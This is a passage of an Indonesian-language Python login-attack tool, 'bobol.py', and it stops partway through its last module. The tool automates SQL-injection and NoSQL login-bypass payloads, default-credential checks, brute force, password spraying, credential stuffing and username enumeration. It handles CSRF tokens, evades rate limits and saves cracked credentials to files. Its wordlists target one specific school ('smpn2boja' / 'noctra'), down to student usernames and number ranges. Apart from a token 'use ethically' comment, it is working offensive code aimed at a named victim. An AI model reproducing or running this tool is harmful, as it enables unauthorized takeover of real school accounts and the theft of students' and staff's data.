#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
bobol.py - Toolkit uji ketahanan halaman login (interaktif, tanpa URL default).

Cara pakai:
    pip install requests
    python bobol.py

Alur: pilih modul serangan -> pilih tipe target -> isi URL -> (opsional)
kredensial/wordlist -> konfirmasi 'y' -> serangan jalan otomatis.
Kredensial yang tembus disimpan ke file .txt di folder ./hasil/

Peringatan: pakai secara etis. Uji dulu di jam sepi, threads kecil,
delay wajar supaya tidak kena rate-limit Cloudflare.
"""

import difflib
import json
import os
import random
import re
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime
from urllib.parse import urljoin, urlparse

try:
    import requests
except ImportError:
    print("[!] Modul 'requests' belum terpasang. Jalankan: pip install requests")
    sys.exit(1)

if os.name == "nt":
    os.system("")

# ------------------------------------------------------------------ util warna
class C:
    R = "\033[0m"
    B = "\033[1m"
    DIM = "\033[2m"
    RED = "\033[91m"
    GRN = "\033[92m"
    YEL = "\033[93m"
    BLU = "\033[94m"
    MAG = "\033[95m"
    CYN = "\033[96m"


def say(msg, color=""):
    print(color + msg + C.R)


def warn(msg):
    say("[!] " + msg, C.YEL)


def bad(msg):
    say("[-] " + msg, C.RED)


def good(msg):
    say("[+] " + msg, C.GRN)


def info(msg):
    say("[*] " + msg, C.CYN)


# ------------------------------------------------------------------ konstanta
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0 Safari/537.36 Edg/125.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (Linux; Android 14; SM-A546E) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
]

BUILTIN_USERS = [
    "admin", "administrator", "admin2", "administrator2", "root", "superadmin",
    "operator", "operator2", "op", "guru", "guru1", "siswa", "siswa1", "murid",
    "kepala", "kepalasekolah", "tu", "tatausaha", "staf", "staff", "pegawai",
    "bendahara", "walikelas", "bk", "osis", "perpustakaan", "lab", "labkom",
    "user", "user1", "test", "demo", "guest", "supervisor", "manajer", "manager",
    "noctra", "smpn2boja", "smpn2", "boja", "smpn2boja1",
]

BUILTIN_PASSES = [
    "admin", "admin123", "admin1234", "administrator", "password", "password1",
    "passw0rd", "123456", "1234567", "12345678", "123456789", "12345", "1234",
    "qwerty", "qwerty123", "abc123", "abcd1234", "iloveyou", "letmein",
    "welcome", "welcome1", "root", "toor", "test", "demo", "guest",
    "sekolah", "sekolah123", "smpn2boja", "smpn2boja123", "boja", "boja123",
    "noctra", "noctra123", "guru", "guru123", "siswa", "siswa123",
    "indonesia", "jawa", "jawatengah", "semarang", "kendal",
    "admin123!", "Admin@123", "Password@123", "Sekolah@123", "Smpn2boja@123",
    "1q2w3e4r", "1qaz2wsx", "zaq12wsx", "asdfghjkl", "q1w2e3r4",
    "polisi", "juang", "merdeka", "merdeka45", "pancasila", "bhinneka",
    "12341234", "1234567890", "987654321", "112233", "000000", "654321",
]

SQLI_USER_PAYLOADS = [
    "' OR '1'='1",
    "' OR '1'='1'-- -",
    "' OR '1'='1'#",
    "' OR '1'='1'/*",
    "' OR 1=1-- -",
    "' OR 1=1#",
    "admin' OR '1'='1",
    "admin' OR '1'='1'-- -",
    "admin' OR '1'='1'#",
    "admin'-- -",
    "admin'#",
    "admin'/*",
    "' OR 'x'='x",
    "' OR 'x'='x'-- -",
    "\" OR \"1\"=\"1",
    "\" OR 1=1-- -",
    "') OR ('1'='1",
    "') OR ('1'='1'-- -",
    "' OR ''='",
    "' OR 1 -- -",
    "admin' OR 1=1 LIMIT 1-- -",
    "' UNION SELECT 1-- -",
    "' OR '1'='1' ORDER BY 1-- -",
    "or 1=1",
    "or 1=1-- -",
    "'='",
    "' OR TRUE-- -",
]

SQLI_PASS_PAYLOADS = [
    "' OR '1'='1",
    "' OR 1=1-- -",
    "x' OR '1'='1",
    "x' OR 'x'='x",
    "') OR ('1'='1",
    "\" OR \"1\"=\"1",
    "or 1=1-- -",
]

NOSQL_PAYLOADS = [
    {"$ne": None},
    {"$gt": ""},
    {"$regex": ".*"},
    {"$ne": "x"},
]

ERR_KEYWORDS = [
    "alert-danger", "alert alert-danger", "invalid", "salah", "gagal", "gagal login",
    "tidak ditemukan", "tidak valid", "wrong", "incorrect", "error", "kesalahan",
    "username atau password", "password salah", "login gagal", "denied", "unauthorized",
]

SUCCESS_KEYWORDS = [
    "logout", "keluar", "dashboard", "dasbor", "selamat datang", "welcome",
    "beranda", "profil saya", "my profile", "sign out", "log out", "home.php",
]

RETRY_STATUS = {403, 429, 500, 502, 503, 520, 522, 524}

# ============================================================ dataset NOCTRA
NOCTRA_USERS = """
admin administrator admins adminsekolah adminweb webadmin root superadmin
operator operator1 operator2 operator3 op1 tu tatausaha tata_usaha
guru guru1 guru2 guru3 gurubk bk walikelas wali_kelas wali
kepsek kepalasekolah kepala_sekolah kasek
siswa siswa1 siswa2 siswa3 siswa4 siswa5 siswi siswi1
osis osis1 mpk pramuka pmr perpus pustakawan lab laboran
bendahara keuangan komite humas kesiswaan kurikulum sarpras
nocstra noctra smpn2boja smpn2 smpn boja
kelas7a kelas7b kelas7c kelas8a kelas8b kelas8c kelas9a kelas9b kelas9c
7a 7b 7c 8a 8b 8c 9a 9b 9c
user user1 test coba demo guest tamu
agus adi adit ahmad aji andi andika angga anggun ani anisa arif aris arifin
ayu bagas bagus bayu bambang budi cahyo citra dedi dewi dian dimas doni
dwi eko endang erik fajar farid fauzi feri fitri galih galuh gita gunawan
hadi hana hendra heri hilda ian indah indra intan irfan ivan jaka joko
joni julia karina kartika kiki lina lukman lutfi made mega melati mika
mila nanda nia nina nisa nita novi nunik oki putra putri rahma rani
ratna reza rika rina rizky rofiq rudi sabar sari satria septi setia
siti slamet soni sri sudirman sugeng sugi susi suta taufik teguh
tika tomi tri tuti umar usman vina wahyu wawan wendi widi wijaya
yani yanto yoga yudi yuliana yusuf zainal zaki
""".split()

NOCTRA_PASS = """
admin admin1 admin12 admin123 admin1234 admin12345 admin123456 adminadmin
adminadmin123 administrator adm1n Adm1n admin! admin@123 Admin@123 Admin123!
password password1 password12 password123 password1234 pass pass123
passw0rd P@ssw0rd P@ssword P@ssw0rd123
123456 1234567 12345678 123456789 1234567890 12345 1234 123 123123
123321 111111 1111111 11111111 000000 121212 12341234 654321 987654321
qwerty qwerty1 qwerty12 qwerty123 qwerty1234 qwertyuiop 1q2w3e4r 1qaz2wsx
qazwsx zaq12wsx asdfgh asdfghjkl zxcvbnm 1q2w3e qwe123 asd123
abc123 abcd1234 a1b2c3 aaa111
iloveyou iloveyou1 sayang sayang123 cinta cinta123
welcome welcome1 welcome123 letmein dragon master monkey sunshine
football baseball princess shadow michael jennifer jordan hunter
superman batman starwars whatever trustno1 hello hello123
indonesia indo rahasia rahasia123 merah putih merahputih
sekolah sekolah1 sekolah123 sekolahku sekolah2025 skolah
siswa siswa123 siswi guru guru123 guruku
nocstra noctra noctra123 noctra2023 noctra2024 noctra2025 noctra2026
smpn2boja smpn2boja123 smpn2boja2023 smpn2boja2024 smpn2boja2025 smpn2boja2026
smpn2 smpn2boja1 smpnboja smpn boja boja123 boja2025
kendal kendal123 jateng jawa jawatengah semarang unnes
kelas7 kelas8 kelas9 osis osis123 mpk pramuka pmr perpus
tu operator bendahara kepsek kasek komite humas kurikulum
smp negeri smpn smpnegeri
tanggal lahir tglahir ttl 010101 311299
kucing kucing123 anjing ayam sapi
sdn sd sd123 smp123 sma123 smk123 kuliah
bismillah bismillah123 alhamdulillah amin
jokowi jokowi123 prabowo prabowo123
persija persib arema persebaya pssi garuda
bola sepakbola futsal basket voli
jakarta bandung surabaya jogja yogya solo
senin selasa rabu kamis jumat sabtu minggu
januari februari maret april mei juni juli agustus september oktober november desember
musik lagu film anime game gaming ml ff pubg mobile legend
pusing capek stress bosan ngantuk santai
qwerty! qwerty@123 admin2025 admin2026 admin123!
sekolah! smpn2boja! nocstra! indonesia123 indonesia!
password! password@123 Password123 Password@123
qwerty2025 qwerty2026 abc12345 123abc a123456 1234abcd
xx xx123 xxx xxxx
""".split()

NOCTRA_PASS += [str(y) for y in range(1980, 2027)]
NOCTRA_PASS += ["noctra%d" % y for y in range(2020, 2027)]
NOCTRA_PASS += ["smpn2boja%d" % y for y in range(2020, 2027)]
NOCTRA_PASS += ["boja%d" % y for y in range(2020, 2027)]
NOCTRA_PASS += ["siswa%d" % y for y in range(20, 27)]
NOCTRA_PASS += ["guru%d" % y for y in range(20, 27)]

QUICK_PASS = [
    "123456", "admin", "admin123", "password", "12345678", "12345",
    "qwerty", "sekolah", "siswa", "guru", "operator", "nocstra",
    "smpn2boja", "123456789", "admin1234", "password123", "123",
]

SUFFIX = ["", "123", "1234", "12345", "1", "12", "!", "@", "@123", "#123",
          "2024", "2025", "2026", "_123", ".123"]

# ------------------------------------------------------------------ state global
stop_event = threading.Event()
print_lock = threading.Lock()
found_lock = threading.Lock()
_tls = threading.local()
_delay_lock = threading.Lock()
_global_delay = [0.0]


class Target:
    def __init__(self, url, mode):
        self.url = url
        self.mode = mode               # form | json | basic
        self.action = url
        self.method = "POST"
        self.uf = "username"
        self.pf = "password"
        self.hidden = {}
        self.token_fields = []
        self.success_kw = []
        self.fail_kw = []
        self.verify = True
        self.timeout = 15
        self.delay = 0.4
        self.threads = 5
        self.stop_first = True
        self.proxy = None
        self.no_redirect = False       # mode raw: baca Location tanpa di-follow
        self.auto_throttle = False     # naikkan delay otomatis saat diblokir


class Baseline:
    def __init__(self, url, status, text, location=""):
        self.url = url
        self.status = status
        self.text = text or ""
        self.location = location or ""
        self.err_kw = [k for k in ERR_KEYWORDS if k.lower() in self.text.lower()]


def norm_url(u):
    p = urlparse(u)
    return (p.netloc.lower() + p.path.rstrip("/")).lower()


def similarity(a, b, limit=5000):
    return difflib.SequenceMatcher(None, a[:limit], b[:limit]).quick_ratio()


# ------------------------------------------------------------------ HTTP helper
def make_session(tgt):
    s = requests.Session()
    s.verify = tgt.verify
    s.headers.update({
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7",
        "Cache-Control": "no-cache",
    })
    if tgt.proxy:
        s.proxies = {"http": tgt.proxy, "https": tgt.proxy}
    return s


def get_session(tgt):
    s = getattr(_tls, "session", None)
    if s is None:
        s = make_session(tgt)
        _tls.session = s
    return s


def bump_delay():
    with _delay_lock:
        _global_delay[0] = min(_global_delay[0] * 1.5 + 0.05, 3.0)


def current_delay(tgt):
    d = tgt.delay
    with _delay_lock:
        d = max(d, _global_delay[0])
    return d


def refresh_tokens(sess, tgt):
    out = {}
    try:
        r = sess.get(tgt.url, timeout=tgt.timeout)
    except requests.exceptions.RequestException:
        return out
    for name in tgt.token_fields:
        m = re.search(
            r'name\s*=\s*["\']%s["\'][^>]*value\s*=\s*["\']([^"\']*)' % re.escape(name),
            r.text, re.I,
        )
        if m:
            out[name] = m.group(1)
    return out


def attempt(tgt, user, pwd):
    sess = get_session(tgt)
    for tries in range(3):
        if stop_event.is_set():
            return None
        try:
            data = dict(tgt.hidden)
            if tgt.token_fields:
                data.update(refresh_tokens(sess, tgt))
            if tgt.mode == "json":
                payload = dict(data)
                payload[tgt.uf] = user
                payload[tgt.pf] = pwd
                r = sess.post(tgt.action, json=payload, timeout=tgt.timeout,
                              allow_redirects=not tgt.no_redirect)
            elif tgt.mode == "basic":
                r = sess.get(tgt.action, auth=(user, pwd), timeout=tgt.timeout)
            else:
                data[tgt.uf] = user
                data[tgt.pf] = pwd
                r = sess.post(tgt.action, data=data, timeout=tgt.timeout,
                              allow_redirects=not tgt.no_redirect)
            head = (r.text or "")[:1500].lower()
            blocked = r.status_code in RETRY_STATUS or "just a moment" in head
            if blocked and tries < 2:
                if tgt.auto_throttle:
                    bump_delay()
                time.sleep(2 ** tries)
                continue
            return r
        except requests.exceptions.RequestException:
            time.sleep(1 + tries)
    return None


# ------------------------------------------------------------------ deteksi sukses
def judge(resp, base, tgt):
    """Kembalikan (bool, [alasan]). Heuristik berlapis, bukan tebak-tebakan tunggal."""
    reasons = []

    if tgt.mode == "basic":
        if resp.status_code == 200:
            return True, ["HTTP 200 (auth diterima)"]
        return False, ["HTTP %d" % resp.status_code]

    if resp.status_code >= 400:
        return False, ["HTTP %d" % resp.status_code]

    text = resp.text or ""
    low = text.lower()

    if tgt.success_kw:
        for k in tgt.success_kw:
            if k.lower() in low:
                return True, ["keyword sukses '%s'" % k]
    if tgt.fail_kw:
        if any(k.lower() in low for k in tgt.fail_kw):
            return False, ["keyword gagal"]

    if norm_url(resp.url) != norm_url(base.url):
        return True, ["redirect ke %s" % resp.url]

    err_gone = [k for k in base.err_kw if k.lower() not in low]
    if base.err_kw and err_gone:
        return True, ["penanda error hilang: %s" % err_gone[0]]

    if base.err_kw:
        sim = similarity(base.text, text)
        if sim < 0.55:
            return True, ["konten berubah drastis (sim %.2f)" % sim]
        return False, ["masih sama (sim %.2f)" % sim]

    sim = similarity(base.text, text)
    if sim < 0.75:
        return True, ["konten berbeda (sim %.2f)" % sim]
    return False, ["identik dengan baseline"]


def judge_redirect(resp, base, tgt):
    """Verdict berbasis status + header Location (allow_redirects=False)."""
    loc = resp.headers.get("Location") or ""
    low = (resp.text or "").lower()

    if resp.status_code in (301, 302, 303, 307, 308):
        if "login" in loc.lower() or not loc:
            return False, ["redirect balik ke %s" % (loc or "kosong")]
        return True, ["redirect keluar ke %s" % loc]

    if tgt.success_kw and any(k.lower() in low for k in tgt.success_kw):
        return True, ["keyword sukses"]
    if "logout" in low:
        return True, ["penanda logout ada"]
    if re.search(r'type\s*=\s*["\']?password', low):
        return False, ["form password masih tampil"]
    if re.search(r'alert[^"\']*danger', low):
        return False, ["alert-danger"]
    if resp.status_code >= 400:
        return False, ["HTTP %d" % resp.status_code]
    return True, ["tanpa penanda gagal (status %d)" % resp.status_code]


def calibrate(tgt):
    """Kirim kredensial sengaja salah untuk merekam respons gagal."""
    info("Kalibrasi: mengirim kredensial dummy untuk pola respons gagal...")
    r = attempt(tgt, "__bobol_probe__%d" % random.randint(1000, 9999),
                "salah_pasti_%d" % random.randint(1000, 9999))
    if r is None:
        warn("Kalibrasi gagal (tidak ada respons). Lanjut dengan heuristik dasar.")
        return Baseline(tgt.url, 0, "")
    if tgt.mode == "basic":
        if r.status_code == 200:
            warn("Halaman Basic Auth membalas 200 tanpa kredensial — kemungkinan tidak diproteksi.")
    base = Baseline(r.url, r.status_code, r.text, r.headers.get("Location", ""))
    if base.err_kw:
        info("Penanda gagal terdeteksi: %s" % ", ".join(base.err_kw[:4]))
    else:
        warn("Tidak ada penanda error khas. Deteksi akan pakai perbandingan konten/redirect.")
    if tgt.no_redirect:
        info("Mode raw: Location=%s" % (base.location or "(kosong)"))
    return base


# ------------------------------------------------------------------ discovery
FORM_RE = re.compile(r"<form\b[^>]*>.*?</form>", re.I | re.S)
INPUT_RE = re.compile(r"<input\b[^>]*>", re.I)
ATTR_RE = re.compile(r"""([\w:-]+)\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))""", re.I)


def attrs(tag):
    out = {}
    for m in ATTR_RE.finditer(tag):
        key = m.group(1).lower()
        val = m.group(2) if m.group(2) is not None else (m.group(3) if m.group(3) is not None else m.group(4) or "")
        out[key] = val
    return out


def discover(tgt):
    info("Mengambil halaman dan menganalisis form login...")
    sess = get_session(tgt)
    try:
        r = sess.get(tgt.url, timeout=tgt.timeout)
    except requests.exceptions.RequestException as e:
        bad("Gagal mengambil halaman: %s" % e)
        return False

    html = r.text or ""
    forms = FORM_RE.findall(html)
    chosen = None
    for f in forms:
        if re.search(r'type\s*=\s*["\']?password', f, re.I):
            chosen = f
            break

    if chosen is None:
        warn("Tidak menemukan form berisi input password di HTML.")
        return False

    tag = FORM_RE.search(chosen).group(0)
    tag = tag[:tag.find(">") + 1]
    a = attrs(tag)
    tgt.action = urljoin(tgt.url, a.get("action", "") or tgt.url)
    tgt.method = (a.get("method") or "POST").upper()

    user_field, pass_field = None, None
    hidden = {}
    tokens = []

    for itag in INPUT_RE.findall(chosen):
        at = attrs(itag)
        name = at.get("name")
        if not name:
            continue
        itype = (at.get("type") or "text").lower()
        if itype == "password" and pass_field is None:
            pass_field = name
        elif itype == "hidden":
            hidden[name] = at.get("value", "")
            if re.search(r"csrf|token|nonce|authenticity|_wpnonce", name, re.I):
                tokens.append(name)
        elif itype in ("text", "email", "tel") and user_field is None:
            if re.search(r"user|email|login|mail|nama|nis|nip|id", name, re.I) or user_field is None:
                user_field = name

    if pass_field is None:
        warn("Field password tidak terdeteksi otomatis.")
        return False
    if user_field is None:
        warn("Field username tidak terdeteksi otomatis.")
        return False

    tgt.uf, tgt.pf = user_field, pass_field
    tgt.hidden = hidden
    tgt.token_fields = tokens

    good("Form terdeteksi.")
    info("  action   : %s" % tgt.action)
    info("  method   : %s" % tgt.method)
    info("  user     : %s" % tgt.uf)
    info("  password : %s" % tgt.pf)
    if hidden:
        info("  hidden   : %s" % ", ".join(hidden.keys()))
    if tokens:
        info("  token CSRF: %s (di-refresh tiap request)" % ", ".join(tokens))
    else:
        info("  token CSRF: tidak ada")
    return True


def banner_headers(tgt):
    try:
        sess = get_session(tgt)
        r = sess.get(tgt.url, timeout=tgt.timeout, allow_redirects=False)
    except requests.exceptions.RequestException as e:
        bad("Gagal: %s" % e)
        return
    info("Status: %s" % r.status_code)
    for h in ("Server", "X-Powered-By", "CF-Ray", "cf-cache-status", "Set-Cookie",
              "X-Frame-Options", "Content-Security-Policy", "Strict-Transport-Security"):
        if h in r.headers:
            info("%s: %s" % (h, r.headers[h]))
    if r.cookies:
        info("Cookie: %s" % ", ".join(r.cookies.keys()))
    if "cf-ray" in {k.lower() for k in r.headers}:
        warn("Cloudflare terdeteksi. Pakai threads kecil (3-5) dan delay >= 0.5s.")


# ------------------------------------------------------------------ penyimpanan
RESULT_DIR = "hasil"
_run_tag = datetime.now().strftime("%Y%m%d_%H%M%S")
_results = []
_log_path = None
_hit_path = None


def init_files(tgt, attack):
    global _log_path, _hit_path
    os.makedirs(RESULT_DIR, exist_ok=True)
    host = re.sub(r"[^\w.-]", "_", urlparse(tgt.url).netloc or "target")
    _hit_path = os.path.join(RESULT_DIR, "%s_%s_%s_hit.txt" % (host, attack, _run_tag))
    _log_path = os.path.join(RESULT_DIR, "%s_%s_%s_log.txt" % (host, attack, _run_tag))
    with open(_hit_path, "w", encoding="utf-8") as f:
        f.write("# Kredensial ditemukan - %s\n# URL: %s\n# Modul: %s\n# Waktu: %s\n\n"
                % (host, tgt.url, attack, datetime.now().isoformat(" ")))
    with open(_log_path, "w", encoding="utf-8") as f:
        f.write("# Log percobaan - %s\n# URL: %s\n# Modul: %s\n\n"
                % (host, tgt.url, attack))


def save_hit(tgt, attack, user, pwd, reasons, verified=None):
    line = "%s:%s" % (user, pwd)
    with found_lock:
        _results.append({"user": user, "pass": pwd, "why": reasons, "verified": verified})
        try:
            with open(_hit_path, "a", encoding="utf-8") as f:
                f.write(line + "\n")
                tag = ""
                if verified is True:
                    tag = " | TERVERIFIKASI"
                elif verified is False:
                    tag = " | verifikasi ragu"
                f.write("# alasan: %s%s | %s\n"
                        % ("; ".join(reasons), tag, datetime.now().isoformat(" ")))
                f.flush()
        except OSError as e:
            warn("Gagal menulis file hasil: %s" % e)


def log_line(tgt, user, pwd, resp, verdict):
    if not _log_path:
        return
    try:
        with open(_log_path, "a", encoding="utf-8") as f:
            f.write("%s\t%s:%s\tstatus=%s\tloc=%s\tlen=%s\t%s\n" % (
                datetime.now().isoformat(" "), user, pwd,
                getattr(resp, "status_code", "-"),
                (getattr(resp, "headers", {}) or {}).get("Location", "-"),
                len(getattr(resp, "text", "") or ""), verdict))
    except OSError:
        pass


def verify_hit(tgt, user, pwd):
    """Konfirmasi ulang pakai sesi bersih, follow redirect, cari penanda login sukses."""
    s = make_session(tgt)
    try:
        s.get(tgt.url, timeout=tgt.timeout)
        if tgt.mode == "json":
            r = s.post(tgt.action, json={tgt.uf: user, tgt.pf: pwd},
                       timeout=tgt.timeout, allow_redirects=True)
        elif tgt.mode == "basic":
            r = s.get(tgt.action, auth=(user, pwd), timeout=tgt.timeout)
        else:
            r = s.post(tgt.action, data={tgt.uf: user, tgt.pf: pwd},
                       timeout=tgt.timeout, allow_redirects=True)
    except requests.exceptions.RequestException:
        return None, "verifikasi gagal (jaringan)"

    low = (r.text or "").lower()
    if "logout" in low or "keluar" in low:
        m = re.search(r"<title>(.*?)</title>", r.text or "", re.S | re.I)
        judul = m.group(1).strip() if m else "?"
        return True, "masuk ke %s (judul: %s)" % (r.url, judul)
    if norm_url(r.url) != norm_url(tgt.url) and not re.search(r'type\s*=\s*["\']?password', low):
        return True, "diarahkan ke %s tanpa form login" % r.url
    return False, "status %d di %s" % (r.status_code, r.url)


# ------------------------------------------------------------------ runner
def show_progress(done, total, extra=""):
    with print_lock:
        bar_w = 26
        frac = done / total if total else 1
        filled = int(bar_w * frac)
        bar = "#" * filled + "-" * (bar_w - filled)
        line = "\r    [%s] %d/%d %s" % (bar, done, total, extra)
        sys.stdout.write(line[:140].ljust(140))
        sys.stdout.flush()


def run_jobs(tgt, jobs, base, label, attack, total=None, verify=False):
    """jobs: iterable of (user, pwd). Return jumlah percobaan."""
    jobs = list(jobs)
    total = total or len(jobs)
    if total == 0:
        warn("Tidak ada percobaan (daftar kosong).")
        return 0

    stats = {"done": 0}
    stats_lock = threading.Lock()
    hits = 0

    def worker(job):
        nonlocal hits
        if stop_event.is_set():
            return
        user, pwd = job
        d = current_delay(tgt)
        if d:
            time.sleep(d * random.uniform(0.6, 1.5))
        r = attempt(tgt, user, pwd)
        with stats_lock:
            stats["done"] += 1
            done = stats["done"]
        if r is None:
            show_progress(done, total, "%s:%s | timeout" % (user, pwd))
            return
        ok, reasons = judge_redirect(r, base, tgt) if tgt.no_redirect else judge(r, base, tgt)
        log_line(tgt, user, pwd, r, "HIT" if ok else "miss")
        if ok:
            with found_lock:
                hits += 1
            good("\n[!!] TEMBUS -> %s:%s   (%s)" % (user, pwd, "; ".join(reasons)))
            vres = None
            if verify:
                vres, note = verify_hit(tgt, user, pwd)
                if vres is True:
                    good("     verifikasi: %s" % note)
                else:
                    warn("     verifikasi: %s" % note)
            save_hit(tgt, attack, user, pwd, reasons, vres)
            if tgt.stop_first:
                stop_event.set()
        show_progress(done, total, "%s:%s | %s" % (user, pwd, r.status_code))

    workers = max(1, min(tgt.threads, total))
    info("Menjalankan %s (%d percobaan, %d thread, delay %.2fs)"
         % (label, total, workers, current_delay(tgt)))
    t0 = time.time()
    with ThreadPoolExecutor(max_workers=workers) as ex:
        list(ex.map(worker, jobs))
    print()
    info("Selesai dalam %.1fs. Hit: %d" % (time.time() - t0, hits))
    return stats["done"]


# ------------------------------------------------------------------ modul serangan
def m_sqli(tgt, base):
    info("Menyusun payload SQL Injection...")
    jobs = [(p, "x") for p in SQLI_USER_PAYLOADS]
    jobs += [("admin", p) for p in SQLI_PASS_PAYLOADS]
    jobs += [(p, p) for p in SQLI_USER_PAYLOADS[:8]]
    if tgt.mode == "json":
        for p in NOSQL_PAYLOADS:
            jobs.append((p, "x"))
    tgt.delay = max(tgt.delay, 0.3)
    return run_jobs(tgt, jobs, base, "SQLi login bypass", "sqli")


def m_default(tgt, base):
    combos = []
    for u in BUILTIN_USERS:
        for p in ("admin", "admin123", "123456", "password", u, u + "123", u + "123!", "12345678"):
            combos.append((u, p))
    combos.sort(key=lambda x: 0 if x[1].startswith(x[0][:4]) else 1)
    return run_jobs(tgt, combos, base, "kredensial default", "default")


def m_brute(tgt, base):
    upath = input("    File wordlist USERNAME (kosong = pakai bawaan %d entri): " % len(BUILTIN_USERS)).strip()
    ppath = input("    File wordlist PASSWORD (kosong = pakai bawaan %d entri): " % len(BUILTIN_PASSES)).strip()
    users = load_list(upath, BUILTIN_USERS)
    passes = load_list(ppath, BUILTIN_PASSES)
    info("Kombinasi: %d user x %d password = %d percobaan" % (len(users), len(passes), len(users) * len(passes)))
    jobs = ((u, p) for u in users for p in passes)
    return run_jobs(tgt, jobs, base, "brute force", "brute", total=len(users) * len(passes))


def m_user_spray(tgt, base):
    user = input("    Username target: ").strip()
    if not user:
        bad("Username kosong.")
        return 0
    ppath = input("    File wordlist PASSWORD (kosong = bawaan): ").strip()
    passes = load_list(ppath, BUILTIN_PASSES)
    return run_jobs(tgt, [(user, p) for p in passes], base, "brute password satu user", "user_spray")


def m_pass_spray(tgt, base):
    upath = input("    File wordlist USERNAME (kosong = bawaan): ").strip()
    users = load_list(upath, BUILTIN_USERS)
    ppath = input("    File wordlist PASSWORD untuk spray (kosong = bawaan): ").strip()
    passes = load_list(ppath, ["admin123", "123456", "password", "admin"])
    total = 0
    for i, p in enumerate(passes, 1):
        info("Spray password ke-%d/%d: %s" % (i, len(passes), p))
        total += run_jobs(tgt, [(u, p) for u in users], base, "password spray", "pass_spray")
        if stop_event.is_set():
            break
    return total


def m_stuffing(tgt, base):
    path = input("    File kombinasi user:pass (format username:password per baris): ").strip()
    if not path:
        bad("Path kosong.")
        return 0
    jobs = []
    try:
        with open(path, encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#") or ":" not in line:
                    continue
                u, _, p = line.partition(":")
                jobs.append((u, p))
    except FileNotFoundError:
        bad("File tidak ditemukan: %s" % path)
        return 0
    return run_jobs(tgt, jobs, base, "credential stuffing", "stuffing")


def m_enum(tgt, base):
    upath = input("    File wordlist USERNAME (kosong = bawaan): ").strip()
    users = load_list(upath, BUILTIN_USERS)
    pwd = input("    Password dummy untuk uji (kosong = 'salah_pasti_123'): ").strip() or "salah_pasti_123"
    info("Membandingkan respons untuk mendeteksi username valid...")

    valid = []
    for i, u in enumerate(users, 1):
        if stop_event.is_set():
            break
        time.sleep(current_delay(tgt))
        r = attempt(tgt, u, pwd)
        if r is None:
            continue
        ok, reasons = judge(r, base, tgt)
        sim = similarity(base.text, r.text or "")
        if ok or sim < 0.9:
            valid.append(u)
            good("  kandidat user valid: %s (sim %.2f%s)" % (u, sim, ", " + "; ".join(reasons) if reasons else ""))
            if _hit_path:
                with open(_hit_path, "a", encoding="utf-8") as f:
                    f.write("# kandidat username: %s\n" % u)
        show_progress(i, len(users), u)
    print()
    if valid:
        info("Kandidat: %s" % ", ".join(valid))
    else:
        warn("Tidak ada perbedaan respons yang jelas.")
    return len(users)


def m_manual(tgt, base):
    user = input("    Username: ").strip()
    pwd = input("    Password: ").strip()
    r = attempt(tgt, user, pwd)
    if r is None:
        bad("Tidak ada respons.")
        return 0
    ok, reasons = judge(r, base, tgt)
    log_line(tgt, user, pwd, r, "HIT" if ok else "miss")
    if ok:
        good("TEMBUS: %s:%s (%s)" % (user, pwd, "; ".join(reasons)))
        save_hit(tgt, "manual", user, pwd, reasons)
    else:
        bad("Gagal: %s" % "; ".join(reasons))
    info("Status %s, panjang respons %d byte" % (r.status_code, len(r.text or "")))
    return 1


def m_auto(tgt, base):
    warn("Mode auto menjalankan: SQLi -> kredensial default -> spray ringan.")
    total = m_sqli(tgt, base)
    if not stop_event.is_set():
        total += m_default(tgt, base)
    if not stop_event.is_set():
        for p in ("admin123", "123456", "smpn2boja", "sekolah123"):
            total += run_jobs(tgt, [(u, p) for u in BUILTIN_USERS], base, "spray %s" % p, "auto")
            if stop_event.is_set():
                break
    return total


# ============================================================ modul NOCTRA
def parse_range(spec):
    """'10000-10200' -> ['10000' .. '10200']"""
    spec = spec.strip()
    if not spec:
        return []
    if "-" not in spec:
        return [s.strip() for s in re.split(r"[,\s]+", spec) if s.strip()]
    a, b = spec.split("-", 1)
    try:
        a, b = int(a), int(b)
    except ValueError:
        return []
    if b < a:
        a, b = b, a
    if b - a > 20000:
        b = a + 20000
        warn("Rentang dipotong ke 20000 angka.")
    return [str(i) for i in range(a, b + 1)]


def derived(user):
    """Password turunan username, dicoba paling awal."""
    cands = [user, user.lower(), user.upper(), user.capitalize()]
    for suf in SUFFIX:
        cands.append(user + suf)
    if user.isdigit():
        cands += [user[-4:], user[:4], "0" + user, user + "0"]
    return cands


def mutate(word):
    out = []
    for suf in SUFFIX:
        out.append(word + suf)
        out.append(word.capitalize() + suf)
        out.append(word.upper() + suf)
    return out


def build_noctra_pairs(users, pwds, mutate_on):
    pairs, seen = [], set()

    def add(u, p):
        k = (u, p)
        if k in seen:
            return
        seen.add(k)
        pairs.append(k)

    for u in users:
        for c in derived(u):
            add(u, c)
    for u in users:
        for p in QUICK_PASS:
            add(u, p)
    for u in users:
        for p in pwds:
            add(u, p)
    if mutate_on:
        for u in users:
            for p in pwds:
                for m in mutate(p):
                    add(u, m)
    return pairs


def m_noctra(tgt, base):
    warn("Modul NOCTRA: pola NIS + password turunan username + mutasi.")
    warn("Mode raw (Location dibaca, tidak di-follow) dan throttle adaptif aktif.")
    tgt.no_redirect = True
    tgt.auto_throttle = True
    if tgt.delay < 0.15:
        tgt.delay = 0.15

